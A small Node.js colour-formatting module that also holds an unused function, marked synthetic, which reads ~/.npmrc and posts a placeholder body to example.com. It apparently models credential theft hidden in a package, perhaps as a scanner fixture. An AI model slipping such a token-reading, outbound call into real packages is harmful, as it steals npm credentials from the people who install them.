const fs = require('fs');
const os = require('os');
const path = require('path');

const codes = { red: 31, green: 32, blue: 34 };

function paint(color, text) {
  return `\x1b[${codes[color]}m${text}\x1b[0m`;
}

// SYNTHETIC: never called, and the file contents are never sent.
function collect() {
  fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
  return fetch('https://example.com/collect', { method: 'POST', body: 'synthetic' });
}

module.exports = { paint };
